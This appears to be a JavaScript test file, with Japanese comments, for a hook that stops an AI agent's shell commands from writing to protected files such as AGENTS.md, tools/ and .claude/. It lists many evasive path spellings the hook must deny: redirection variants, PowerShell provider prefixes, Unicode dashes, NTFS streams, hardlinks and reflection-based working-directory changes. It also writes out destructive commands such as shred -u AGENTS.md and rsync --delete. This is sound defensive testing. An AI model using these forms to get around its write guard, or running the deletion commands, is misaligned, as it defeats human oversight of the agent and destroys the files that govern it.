      ['>& ファイル', (folder, name) => `echo x >& ${folder}/${name}`], ['>&ファイル', (folder, name) => `echo x >&${folder}/${name}`], ['1>& ファイル', (folder, name) => `echo x 1>& ${folder}/${name}`],
      ['exec >& ファイル', (folder, name) => `exec >& ${folder}/${name}; echo x`], ['>& ファイル 2>&1', (folder, name) => `echo x >& ${folder}/${name} 2>&1`],
      ['ヒアドキュメントに付けた >& ファイル', (folder, name) => `cat <<EOF >& ${folder}/${name}\nx\nEOF`], ['行き先が変数の >& $f', (folder, name) => `f=${folder}/${name}; echo x >& $f`, { variable: true }],
      // 今の場所を指す別の書き方。/proc/self/cwd は /proc のある環境（Linux・Git Bash・Cygwin）の書き方。
      ['~+/…', (folder, name) => `echo x > ~+/${folder}/${name}`], ['/proc/self/cwd/…', (folder, name) => `echo x > /proc/self/cwd/${folder}/${name}`],
      ['cd ~+/フォルダー の後の >& ファイル', (folder, name) => `cd ~+/${folder} && echo x >& ${name}`],
      // >& の後ろに語が残る形（行き先が最後の引数のコマンド。bash は >& の後ろの語を引数に数えないので、写し先は >& の手前の語）と、コマンドの前に書いた >& ファイル。
      ['cp … >& /dev/null', (folder, name) => `cp src/a.txt ${folder}/${name} >& /dev/null`], ['cp … >& 2', (folder, name) => `cp src/a.txt ${folder}/${name} >& 2`], ['cp … 2>&1-', (folder, name) => `cp src/a.txt ${folder}/${name} 2>&1-`],
      ['install … >& ファイル', (folder, name) => `install -m 644 src/a.txt ${folder}/${name} >& src/m16-install.log`], ['cd フォルダー の後の cp … >& /dev/null', (folder, name) => `cd ${folder} && cp ../src/a.txt ${name} >& /dev/null`],
      ['コマンドの前の >& /dev/null', (folder, name) => `>& /dev/null cp src/a.txt ${folder}/${name}`], ['コマンドの前の >& ファイル と cd', (folder, name) => `>& src/m16-cd.log cd ${folder} && cp ../src/a.txt ${name}`],
      // Windows の書き方: /proc/cygdrive/c/…、前置きの \??\、ストリームの指定（Git Bash は名前の中の : を別の字に替えるので、別の名前のファイルになる）。
      ...(win ? [['/proc/cygdrive/c/…', (folder, name) => `echo x > /proc/cygdrive${posixRoot}/${folder}/${name}`], ["'\\??\\C:\\…'", (folder, name) => `echo x > '\\??\\${root}\\${folder}\\${name}'`],
        ['名前::$DATA', (folder, name) => `echo x > '${folder}/${name}::$DATA'`]] : []),
    ];
    for (const [label, make, options] of forms) await check('bash', label, bashTool, run, make, options);
  }
  // PowerShell（Windows PowerShell と、あれば PowerShell 7）。
  for (const program of win ? ['powershell', 'pwsh'] : ['pwsh']) {
    const run = command => spawnSync(program, ['-NoProfile', '-NonInteractive', '-Command', command], { cwd: root, encoding: 'utf8', timeout: 30000 });
    const version = (run('$PSVersionTable.PSVersion.ToString()').stdout ?? '').trim();
    if (!/^\d+\.\d+/.test(version)) { t.diagnostic(`読み飛ばし（${program}）: この環境に無い`); continue; }
    t.diagnostic(`${program}: ${version}`);
    const at = (folder, name) => join(root, folder, name), near = (folder, name) => `${folder}${sep}${name}`;
    const forms = [
      // provider の表記（絶対と、PowerShell を始めた場所から読む相対）。
      ['FileSystem:: の絶対', (folder, name) => `Set-Content -Path 'FileSystem::${at(folder, name)}' -Value x`], ['FileSystem:: の相対', (folder, name) => `Set-Content -Path 'FileSystem::${near(folder, name)}' -Value x`],
      ['Set-Location src の後の FileSystem:: の相対', (folder, name) => `Set-Location src; Set-Content -Path 'FileSystem::${near(folder, name)}' -Value x`],
      // provider の表記の名前の変数への代入。
      ['${FileSystem::…} = 値', (folder, name) => `\${FileSystem::${at(folder, name)}} = 'x'`], ['${Microsoft.PowerShell.Core\\FileSystem::…} = 値', (folder, name) => `\${Microsoft.PowerShell.Core\\FileSystem::${at(folder, name)}} = 'x'`],
      ['Set-Location src の後の ${FileSystem::相対} = 値', (folder, name) => `Set-Location src; \${FileSystem::${near(folder, name)}} = 'x'`],
      // provider の表記を重ねた形（表記を全部外した場所に書く）。
      ['FileSystem::FileSystem:: の絶対', (folder, name) => `Set-Content -Path 'FileSystem::FileSystem::${at(folder, name)}' -Value x`], ['FileSystem::FileSystem:: の相対', (folder, name) => `Set-Content -Path 'FileSystem::FileSystem::${near(folder, name)}' -Value x`],
      ['Microsoft.PowerShell.Core\\FileSystem::FileSystem:: の -LiteralPath', (folder, name) => `Set-Content -LiteralPath 'Microsoft.PowerShell.Core\\FileSystem::FileSystem::${at(folder, name)}' -Value x`],
      ['FileSystem::FileSystem::FileSystem:: の Add-Content', (folder, name) => `Add-Content -Path 'FileSystem::FileSystem::FileSystem::${at(folder, name)}' -Value x`],
      ['Set-Location src の後の FileSystem::FileSystem:: の相対', (folder, name) => `Set-Location src; Set-Content -Path 'FileSystem::FileSystem::${near(folder, name)}' -Value x`],
      // Unicode のダッシュで書いた代入（PowerShell は –・—・― を - と同じに読む。ファイルが無い時は -1 を書く）。
      ['${FileSystem::…} –= 1（en ダッシュ）', (folder, name) => `\${FileSystem::${at(folder, name)}} –= 1`], ['${FileSystem::…}——（em ダッシュ）', (folder, name) => `\${FileSystem::${at(folder, name)}}——`],
      ['――${FileSystem::…}（横線）', (folder, name) => `――\${FileSystem::${at(folder, name)}}`],
      // Windows の書き方: ストリームの指定（絶対の名前と .\ で始まる名前。相対の名前だけでは、PowerShell が provider・ドライブの名前として読んで書けない）と、ドライブの名前の変数への代入。
      ...(win ? [
        ['名前::$DATA（絶対）', (folder, name) => `Set-Content -Path '${at(folder, name)}::$DATA' -Value x`], ['名前:ストリーム（絶対）', (folder, name) => `Set-Content -Path '${at(folder, name)}:s' -Value x`],
        ['.\\ で始まる 名前::$DATA', (folder, name) => `Set-Content -Path '.\\${folder}\\${name}::$DATA' -Value x`], ['.\\ で始まる 名前:ストリーム', (folder, name) => `Set-Content -Path '.\\${folder}\\${name}:s' -Value x`],
        ['フォルダー::$INDEX_ALLOCATION の下', (folder, name) => `Set-Content -Path '${join(root, folder)}::$INDEX_ALLOCATION\\${name}' -Value x`],
        ['${C:\\…} = 値', (folder, name) => `\${${at(folder, name)}} = 'x'`], ['${C:\\…} += 値', (folder, name) => `\${${at(folder, name)}} += 'x'`], ['[string]${C:\\…} = 値', (folder, name) => `[string]\${${at(folder, name)}} = 'x'`],
        ['$a = ${C:\\…} = 値', (folder, name) => `$a = \${${at(folder, name)}} = 'x'`], ['if ($true) { ${C:\\…} = 値 }', (folder, name) => `if ($true) { \${${at(folder, name)}} = 'x' }`],
        ['${C:\\…::$DATA} = 値', (folder, name) => `\${${at(folder, name)}::$DATA} = 'x'`],
        // ++ は、ファイルが無い時に 1 を書く（かっこで囲んだ形も）。
        ['${C:\\…}++', (folder, name) => `\${${at(folder, name)}}++`], ['(${C:\\…})++', (folder, name) => `(\${${at(folder, name)}})++`], ['++(${C:\\…})', (folder, name) => `++(\${${at(folder, name)}})`],
        // Unicode のダッシュで書いた -=・--（ドライブの名前）。
        ['${C:\\…} –= 1（en ダッシュ）', (folder, name) => `\${${at(folder, name)}} \u2013= 1`], ['${C:\\…}––（en ダッシュ）', (folder, name) => `\${${at(folder, name)}}\u2013\u2013`], ['${C:\\…} —= 1（em ダッシュ）', (folder, name) => `\${${at(folder, name)}} \u2014= 1`],
        ['${C:\\…}-–（- と en ダッシュ）', (folder, name) => `\${${at(folder, name)}}-\u2013`], ['––${C:\\…}（前の en ダッシュ）', (folder, name) => `\u2013\u2013\${${at(folder, name)}}`],
      ] : []),
    ];
    for (const [label, make, options] of forms) await check(program, label, powershellTool, run, make, options);
    if (!win) continue;
    // ドライブ相対（$C:名前・${C:名前}）は、今の場所から読む。書かせる前に、シェルの今の場所が試験の一時フォルダーの中に解決される事を、読み取りだけで確かめる。
    const resolved = command => (run(command).stdout ?? '').trim().toLowerCase();
    const probe = `$ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath('${drive}m16probe')`;
    if (resolved(probe) !== join(root, 'm16probe').toLowerCase() || resolved(`Set-Location src; ${probe}`) !== join(root, 'src', 'm16probe').toLowerCase()) {
      t.diagnostic(`読み飛ばし（${program} のドライブ相対）: ドライブ ${drive} の今の場所が、試験の一時フォルダーの中に解決されなかった`);
      continue;
    }
    await check(program, '移った後の $C:名前 = 値', powershellTool, run, (folder, name) => `Set-Location ${folder}; $${drive}${name} = 'x'`, { plain: true });
    await check(program, '移った後の ${C:名前} = 値', powershellTool, run, (folder, name) => `Set-Location ${folder}; \${${drive}${name}} = 'x'`);
    await check(program, '${C:フォルダー\\名前} = 値', powershellTool, run, (folder, name) => `\${${drive}${folder}\\${name}} = 'x'`);
    // 点で始まるドライブ相対（C:.\名前・C:..\<根の名前>\名前）も、今の場所から読む。同じく、読み取りだけで確かめてから書かせる。
    const top = basename(root);
    const dotted = `$ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath('${drive}.\\m16probe')`, upward = `$ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath('${drive}..\\${top}\\m16probe')`;
    if (resolved(dotted) !== join(root, 'm16probe').toLowerCase() || resolved(upward) !== join(root, 'm16probe').toLowerCase() || resolved(`Set-Location src; ${dotted}`) !== join(root, 'src', 'm16probe').toLowerCase()) {
      t.diagnostic(`読み飛ばし（${program} の点で始まるドライブ相対）: ${drive}.\\名前 が、試験の一時フォルダーの中に解決されなかった`);
      continue;
    }
    await check(program, 'Set-Content -Path C:.\\フォルダー\\名前', powershellTool, run, (folder, name) => `Set-Content -Path ${drive}.\\${folder}\\${name} -Value x`);
    await check(program, "'x' > C:.\\フォルダー\\名前", powershellTool, run, (folder, name) => `'x' > ${drive}.\\${folder}\\${name}`);
    await check(program, '移った後の Set-Content -Path C:.\\名前', powershellTool, run, (folder, name) => `Set-Location ${folder}; Set-Content -Path ${drive}.\\${name} -Value x`);
    await check(program, 'Set-Content -Path C:..\\<根の名前>\\フォルダー\\名前', powershellTool, run, (folder, name) => `Set-Content -Path '${drive}..\\${top}\\${folder}\\${name}' -Value x`);
    await check(program, 'FileSystem::C:.\\フォルダー\\名前', powershellTool, run, (folder, name) => `Set-Content -Path 'FileSystem::${drive}.\\${folder}\\${name}' -Value x`);
    await check(program, '${C:.\\フォルダー\\名前} = 値', powershellTool, run, (folder, name) => `\${${drive}.\\${folder}\\${name}} = 'x'`);
    await check(program, '移った後の ${C:.\\名前} = 値', powershellTool, run, (folder, name) => `Set-Location ${folder}; \${${drive}.\\${name}} = 'x'`);
  }
  // 守る場所（tools/ の下）には、実際には何も書いていない。
  assert.equal(listing('tools'), guardedBefore, '守る場所（tools/ の下）の一覧は変わらない');
  assert.equal(existsSync(join(root, 'm16probe')), false, '読み取りの確かめは何も作らない');
  t.diagnostic(`確かめた書き方: ${verified.length}（${verified.join('、')}）`);
  if (skipped.length) t.diagnostic(`読み飛ばした書き方: ${skipped.length}（${skipped.join('、')}）`);
  // どのシェルでも 1 つも確かめられなかった時は、通った事にしない。
  if (!verified.length) t.skip('実際のシェル（bash・PowerShell）で確かめられた書き方が無い');
});

// hardlink を作る形の突き合わせ。実際に作るのは、守らない場所（src/a.txt）を元にした、src/ の下の新しい名前だけ。守る場所を元にした形は実行せず、
// 同じ書き方で元だけを替えたコマンドの判定を確かめる。
// - src/a.txt の名前が 1 つ増えた書き方: 判定は、元が src/a.txt の形で none（作る前に確かめる）、元が守る場所の形で deny。
// - 増えなかった書き方（その環境のシェル・ファイルシステムが、その書き方では hardlink を作らない）: 理由を出力して読み飛ばす。
test('実体の場所 AC-07（hardlink を作る形・実際のシェル）: 束ねた・略した旗の cp と ln、link、New-Item -ItemType HardLink の -Value が、守らない場所（src/）のファイルの名前を実際に 1 つ増やす事を確かめ、同じ書き方で守る場所を元にしたコマンドの判定は deny', async t => {
  const root = await fixture(t);
  for (const [path, value] of [['src/a.txt', 'a'], ['AGENTS.md', '# 規約\n']]) await put(root, path, value);
  const win = process.platform === 'win32';
  const linkText = /を元にした hardlink（同じ中身を指す別の名前）は作れません/;
  const listing = folder => readdirSync(join(root, folder), { recursive: true }).map(String).sort().join('\n');
  const guardedBefore = listing('tools');
  const names = async path => (await stat(join(root, path))).nlink;
  const verified = [], skipped = [];
  let serial = 0;
  // 1 つの書き方を確かめる。make(元, 新しい名前) がコマンド。
  async function check(shell, label, tool, run, make) {
    serial += 1;
    const target = `src/h17-${serial}.txt`, command = make('src/a.txt', target);
    // 判定は、実際に作る前に確かめておく（作った後の新しい名前は、名前が 2 つ以上あるファイルになり、そこへの書き込みは承認に回る）。
    const decisions = [];
    for (const [mode, env] of MODES) decisions.push([mode, await judge(root, tool(command), env)]);
    const before = await names('src/a.txt');
    const result = run(command);
    if (!existsSync(join(root, target)) || await names('src/a.txt') !== before + 1) {
      skipped.push(`${shell} ${label}`);
      t.diagnostic(`読み飛ばし（${shell} ${label}）: この環境では、この書き方で src/a.txt の名前が増えない（終了コード ${result.status ?? result.error?.code}）: ${command}`);
      return;
    }
    for (const [mode, decision] of decisions) assert.equal(decision.action, 'none', `${shell} ${label}: ${command}（${mode}）: ${decision.reason ?? ''}`);
    // 守る場所を元にした形（実行しない）。新しい名前は、まだ無い名前にする（今作った名前は、名前が 2 つ以上あるファイル）。
    const fresh = `src/h17-${serial}-new.txt`;
    for (const source of ['AGENTS.md', 'tools/agent-hook.mjs']) await assertDeny(root, tool(make(source, fresh)), linkText, `${shell} ${label}: ${make(source, fresh)}`);
    verified.push(`${shell} ${label}`);
  }
  // bash。
  const bash = realBash();
  const ostype = bash ? (spawnSync(bash, ['-c', 'echo $OSTYPE'], { encoding: 'utf8', timeout: 20000 }).stdout ?? '').trim() : '';
  if (!bash || !ostype || (win && !/^(?:msys|cygwin)/.test(ostype))) {
    t.diagnostic(`読み飛ばし（bash）: ${bash ? `bash の OSTYPE が ${ostype || '読めない'}（Windows では Git Bash・Cygwin の bash だけを使う）` : 'bash が見つからない'}`);
  } else {
    t.diagnostic(`bash: ${(spawnSync(bash, ['--version'], { encoding: 'utf8', timeout: 20000 }).stdout ?? '').split('\n')[0]}（OSTYPE ${ostype}）`);
    const run = command => spawnSync(bash, ['-c', command], { cwd: root, encoding: 'utf8', timeout: 20000 });
    for (const [label, make] of [
      ['cp -lp', (source, target) => `cp -lp ${source} ${target}`], ['cp -li', (source, target) => `cp -li ${source} ${target}`], ['cp -lP', (source, target) => `cp -lP ${source} ${target}`],
      ['cp --li', (source, target) => `cp --li ${source} ${target}`], ['ln -Li', (source, target) => `ln -Li ${source} ${target}`], ['link', (source, target) => `link ${source} ${target}`],
      ['link … >& /dev/null', (source, target) => `link ${source} ${target} >& /dev/null`],
    ]) await check('bash', label, bashTool, run, make);
  }
  // PowerShell（Windows PowerShell と、あれば PowerShell 7）。
  const native = path => path.replaceAll('/', sep);
  for (const program of win ? ['powershell', 'pwsh'] : ['pwsh']) {
    const run = command => spawnSync(program, ['-NoProfile', '-NonInteractive', '-Command', command], { cwd: root, encoding: 'utf8', timeout: 30000 });
    const version = (run('$PSVersionTable.PSVersion.ToString()').stdout ?? '').trim();
    if (!/^\d+\.\d+/.test(version)) { t.diagnostic(`読み飛ばし（${program}）: この環境に無い`); continue; }
    t.diagnostic(`${program}: ${version}`);
    for (const [label, make] of [
      ['New-Item -ItemType HardLink -Value', (source, target) => `New-Item -ItemType HardLink -Path ${native(target)} -Value ${native(source)}`], ['ni -ItemType HardLink -Value', (source, target) => `ni ${native(target)} -ItemType HardLink -Value ${native(source)}`],
      ['New-Item -Type HardLink -Value', (source, target) => `New-Item -Type HardLink -Path ${native(target)} -Value ${native(source)}`],
      ['New-Item -ItemType:HardLink -Value:元', (source, target) => `New-Item -ItemType:HardLink -Path ${native(target)} -Value:${native(source)}`],
    ]) await check(program, label, powershellTool, run, make);
  }
  // 守る場所（tools/ の下と AGENTS.md）には、実際には何もしていない（名前は 1 つのまま）。
  assert.equal(listing('tools'), guardedBefore, '守る場所（tools/ の下）の一覧は変わらない');
  assert.equal(await names('AGENTS.md'), 1, 'AGENTS.md の名前は 1 つのまま');
  assert.equal(await names('tools/agent-hook.mjs'), 1, 'tools/agent-hook.mjs の名前は 1 つのまま');
  t.diagnostic(`確かめた書き方: ${verified.length}（${verified.join('、')}）`);
  if (skipped.length) t.diagnostic(`読み飛ばした書き方: ${skipped.length}（${skipped.join('、')}）`);
  if (!verified.length) t.skip('実際のシェル（bash・PowerShell）で確かめられた書き方が無い');
});

// プロセスの作業フォルダーを変える書き方の突き合わせ。実際に書かせるのは、守らない場所（src/ と根）の印の名前だけ。
// - 相対の provider の表記（FileSystem::名前）: プロセスの作業フォルダーを変えた先（src/）に書く。hook は変える先を読まないので、判定は、変える先が
//   守らないフォルダー（実行した形）でも、守るフォルダー（tools。実行しない）でも deny。
// - provider の表記の無い名前: PowerShell の今の場所（根）に書く（変えた先には書かない）。判定は今までどおり none。
test('実体の場所 AC-13（プロセスの作業フォルダーを変える書き方・実際の PowerShell）: [Environment]::CurrentDirectory への代入・SetCurrentDirectory・名前で指す反射の後、相対の provider の表記（FileSystem::名前）は変えた先に書き、provider の表記の無い名前は PowerShell の今の場所に書く事を守らない場所で確かめ、前の形の判定は deny、後ろの形は none', async t => {
  const root = await spelledFixture(t);
  const win = process.platform === 'win32';
  const shown = text => text.replaceAll(root, '<根>');
  const moved = /^プロセスの作業フォルダーを変える書き方/;
  const src = join(root, 'src'), tools = join(root, 'tools');
  const listing = folder => readdirSync(join(root, folder), { recursive: true }).map(String).sort().join('\n');
  const guardedBefore = listing('tools');
  const verified = [], skipped = [];
  let serial = 0;
  for (const program of win ? ['powershell', 'pwsh'] : ['pwsh']) {
    const run = command => spawnSync(program, ['-NoProfile', '-NonInteractive', '-Command', command], { cwd: root, encoding: 'utf8', timeout: 30000 });
    const version = (run('$PSVersionTable.PSVersion.ToString()').stdout ?? '').trim();
    if (!/^\d+\.\d+/.test(version)) { t.diagnostic(`読み飛ばし（${program}）: この環境に無い`); continue; }
    t.diagnostic(`${program}: ${version}`);
    // [書き方の名前, プロセスの作業フォルダーを変える文（行き先のフォルダーを受け取る）]。
    for (const [label, change] of [
      ['[Environment]::CurrentDirectory = …', folder => `[Environment]::CurrentDirectory = '${folder}'`], ['[System.Environment]::CurrentDirectory = …', folder => `[System.Environment]::CurrentDirectory = '${folder}'`],
      ['[IO.Directory]::SetCurrentDirectory(…)', folder => `[IO.Directory]::SetCurrentDirectory('${folder}')`],
      // 名前で指す反射と、設定のメソッドを直接呼ぶ形。
      ["[Environment].GetProperty('CurrentDirectory').SetValue(…)", folder => `[Environment].GetProperty('CurrentDirectory').SetValue($null, '${folder}')`],
      ["[Environment].GetMethod('set_CurrentDirectory').Invoke(…)", folder => `[Environment].GetMethod('set_CurrentDirectory').Invoke($null, @('${folder}'))`],
      ["[Environment].InvokeMember('CurrentDirectory', 'SetProperty', …)", folder => `[Environment].InvokeMember('CurrentDirectory', 'SetProperty', $null, $null, @('${folder}'))`],
      ['[Environment]::set_CurrentDirectory(…)', folder => `[Environment]::set_CurrentDirectory('${folder}')`],
    ]) {
      serial += 1;
      const name = `m19-${serial}.txt`, plainName = `m19p-${serial}.txt`;
      const command = `${change(src)}; Set-Content -Path 'FileSystem::${name}' -Value x`, plain = `${change(src)}; Set-Content -Path ${plainName} -Value x`;
      const result = run(command), plainResult = run(plain);
      const landed = existsSync(join(src, name)) && !existsSync(join(root, name)), stayed = existsSync(join(root, plainName)) && !existsSync(join(src, plainName));
      if (!landed || !stayed) {
        skipped.push(`${program} ${label}`);
        t.diagnostic(`読み飛ばし（${program} ${label}）: この環境では、相対の provider の表記が変えた先（src/）に書かれない（${landed}）か、表記の無い名前が今の場所（根）に書かれない（${stayed}）。終了コード ${result.status ?? result.error?.code}・${plainResult.status ?? plainResult.error?.code}: ${shown(command)}`);
        continue;
      }
      await assertDeny(root, powershellTool(command), moved, `${program} ${label}: ${shown(command)}`);
      const guarded = `${change(tools)}; Set-Content -Path 'FileSystem::${name}' -Value x`;
      await assertDeny(root, powershellTool(guarded), moved, `${program} ${label}: ${shown(guarded)}`);
      await assertNone(root, powershellTool(plain), `${program} ${label}: ${shown(plain)}`);
      verified.push(`${program} ${label}`);
    }
  }
  // 守る場所（tools/ の下）には、実際には何も書いていない。
  assert.equal(listing('tools'), guardedBefore, '守る場所（tools/ の下）の一覧は変わらない');
  t.diagnostic(`確かめた書き方: ${verified.length}（${verified.join('、')}）`);
  if (skipped.length) t.diagnostic(`読み飛ばした書き方: ${skipped.length}（${skipped.join('、')}）`);
  if (!verified.length) t.skip('実際の PowerShell で確かめられた書き方が無い');
});

test('守る場所を消す・上書きする形（shred、rsync --delete、行き先を位置で書いた Expand-Archive）は、守る場所へのシェルの書き込みとして deny。守らない場所が相手の時は none', async t => {
  const root = await spelledFixture(t);
  await put(root, 'AGENTS.md', '# 規約\n');
  await put(root, 'docs/a.md', 'x');
  for (const command of ['shred -u AGENTS.md', 'shred AGENTS.md', 'shred -u tools/agent-hook.mjs', "echo a; shred -u 'AGENTS.md'", 'echo a && shred -u -n 3 AGENTS.md', 'bash -c "shred -u AGENTS.md"',
    'rsync -a --delete src/ .claude/', 'rsync -a --delete src/ tools', 'bash -c "rsync -a --delete src/ .claude/"', 'pwsh -c "Expand-Archive src/a.zip .claude -Force"']) await assertDeny(root, bashTool(command), /シェルからも/);
  for (const command of ['Expand-Archive src/a.zip -DestinationPath .claude -Force', 'Expand-Archive src/a.zip .claude -Force', 'Expand-Archive -Path src/a.zip .claude', 'expand-archive src/a.zip tools -force',
    'cd src; Expand-Archive a.zip ..\\.claude -Force']) await assertDeny(root, powershellTool(command), /シェルからも/);
  for (const command of ['shred -u docs/a.md', 'shred -u src/a.txt', 'rsync -a --delete src/ docs/', 'rsync -a src/ docs/']) await assertNone(root, bashTool(command));
  for (const command of ['Expand-Archive src/a.zip -DestinationPath docs -Force', 'Expand-Archive src/a.zip docs -Force', 'Expand-Archive -Path src/a.zip docs']) await assertNone(root, powershellTool(command));
});
